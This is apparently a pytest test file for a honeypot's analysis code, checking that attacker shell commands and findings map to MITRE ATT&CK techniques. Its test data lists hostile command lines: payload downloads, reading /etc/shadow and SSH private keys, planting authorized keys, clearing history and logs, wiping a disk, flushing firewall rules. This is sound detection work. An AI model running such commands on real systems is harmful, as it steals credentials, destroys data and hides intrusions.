import ast
import re
from pathlib import Path

import pytest

import honeypot.deception
from honeypot.analysis import classification
from honeypot.analysis import weights as w
from honeypot.analysis.attack import TECHNIQUES
from honeypot.analysis.classification import Meaning, attack, enumeration, persistence_places
from honeypot.analysis.shell import STAGES, interpret

ROOT = Path(__file__).resolve().parents[2]
TABLES: dict[str, dict[str, Meaning]] = {
    "attack categories": classification.ATTACK_CATEGORIES,
    "enumeration categories": classification.ENUMERATION_CATEGORIES,
    "rules": classification.RULES,
    "database rules": classification.DATABASE_RULES,
}


def _source_strings() -> set[str]:
    """Every text constant in the source of the honeypots."""
    folder = Path(honeypot.deception.__path__[0])
    return {
        node.value
        for path in folder.rglob("*.py")
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8")))
        if isinstance(node, ast.Constant) and isinstance(node.value, str)
    }


@pytest.mark.parametrize("table", TABLES)
def test_every_entry_names_a_known_behaviour_and_technique(table: str) -> None:
    for name, meaning in TABLES[table].items():
        assert meaning.behaviour in w.DEFAULT_WEIGHTS, name
        for use in meaning.techniques:
            assert use.technique in TECHNIQUES, (name, use.technique)


def test_every_behaviour_has_a_title_and_a_weight() -> None:
    assert set(w.TITLES) == set(w.DEFAULT_WEIGHTS)


def test_the_tables_only_name_categories_and_rules_that_honeypots_report() -> None:
    strings = _source_strings()
    # Some rule ids are put together from a prefix and a kind.
    composed = {"modbus-identification"}
    for prefix in ("mysql", "postgresql"):
        composed |= {f"{prefix}-{kind}" for kind in strings if re.fullmatch(r"[a-z-]+", kind)}
    composed |= {f"smb-rpc-{name}" for name in ("svcctl", "atsvc", "taskschd", "samr", "lsarpc")}
    composed |= {f"{name}-starttls-injection" for name in ("imap",)} | {"pop3-stls-injection"}
    for table in ("attack categories", "enumeration categories"):
        assert not set(TABLES[table]) - strings, table
    assert not set(classification.RULES) - strings - composed


def test_every_category_in_the_documentation_is_known() -> None:
    """The documentation of each honeypot lists the findings it reports."""
    known = {"exploit.attempt": classification.ATTACK_CATEGORIES} | {
        "service.enumerated": classification.ENUMERATION_CATEGORIES
    }
    found = 0
    for path in (ROOT / "docs" / "protocols").glob("*.md"):
        text = " ".join(path.read_text(encoding="utf-8").split())
        for event, category in re.findall(
            r"`(exploit\.attempt|service\.enumerated)`, category `([a-z_]+)`", text
        ):
            found += 1
            assert category in known[event], (path.name, category)
    assert found > 100


def test_a_rule_is_looked_up_before_its_category() -> None:
    assert [use.technique for use in attack("docker-exec", "container_deployment").techniques] == [
        "T1609"
    ]
    assert [use.technique for use in attack("other", "container_deployment").techniques] == [
        "T1610"
    ]


def test_database_rules_apply_to_every_database() -> None:
    for database in ("mysql", "postgresql", "mongodb", "redis"):
        meaning = enumeration(f"{database}-server-information", "database_enumeration")
        assert [use.technique for use in meaning.techniques] == ["T1082"]


def test_findings_of_unknown_plugins_have_a_meaning() -> None:
    assert attack("mine", "mine") == Meaning(w.EXPLOITATION)
    assert enumeration("mine", "mine") == Meaning(w.RECONNAISSANCE)


@pytest.mark.parametrize(
    ("text", "techniques"),
    [
        ("dir = /root/.ssh", ["T1098.004"]),
        ("/var/spool/cron/root", ["T1053.003"]),
        ("/etc/systemd/system/x.service", ["T1543.002"]),
        ("/var/www/html/shell.php", ["T1505.003"]),
        ("/tmp/notes.txt", []),
        ("/tmp/.sshfs.d/file", []),
    ],
)
def test_places_that_keep_access(text: str, techniques: list[str]) -> None:
    assert [use.technique for use in persistence_places(text)] == techniques


# Shell commands


def _techniques(line: str) -> set[str]:
    return {use.technique for use in interpret(line).techniques}


@pytest.mark.parametrize(
    ("line", "techniques"),
    [
        ("uname -a", {"T1082"}),
        ("cd /tmp; wget http://host/x || curl -O http://host/x", {"T1105"}),
        ("/bin/busybox wget http://host/x", {"T1105"}),
        ("sudo -n id", {"T1033"}),
        ("LC_ALL=C ps aux | grep miner", {"T1057"}),
        ("cat wget.txt", set()),
        ("echo wget", set()),
        ("cat /etc/shadow", {"T1003.008"}),
        ("echo c3No | base64 -d", {"T1140"}),
        ("crontab -l", set()),
        ("crontab /tmp/jobs", {"T1053.003"}),
        ("echo key >> ~/.ssh/authorized_keys", {"T1098.004"}),
        ("cat ~/.ssh/id_rsa", {"T1552.004"}),
        ("cat ~/.ssh/id_rsa.pub", set()),
        ("unset HISTFILE; history -c", {"T1690", "T1070.003"}),
        ("rm -rf /var/log/auth.log", {"T1685.006"}),
        ("rm -f x.sh", {"T1070.004"}),
        ("dd if=/dev/zero of=/dev/sda", {"T1561"}),
        ("iptables -F", {"T1686"}),
        ("", set()),
        (";;;&&||", set()),
    ],
)
def test_techniques_of_a_command_line(line: str, techniques: set[str]) -> None:
    assert _techniques(line) == techniques


def test_techniques_of_commands_are_known() -> None:
    from honeypot.analysis import shell

    uses = [*shell._PROGRAMS.values(), *(pattern.use for pattern in shell._PATTERNS)]
    assert {use.technique for use in uses} <= set(TECHNIQUES)
    assert set(STAGES.values()) <= set(w.DEFAULT_WEIGHTS)


def test_logging_in_elsewhere_is_movement_between_systems() -> None:
    assert interpret("ssh root@10.0.0.7").behaviours == (w.LATERAL_MOVEMENT,)
    assert interpret("ssh -V").behaviours == ()


def test_a_removal_is_only_suspected_to_hide_something() -> None:
    (use,) = interpret("rm x").techniques
    assert not use.observed
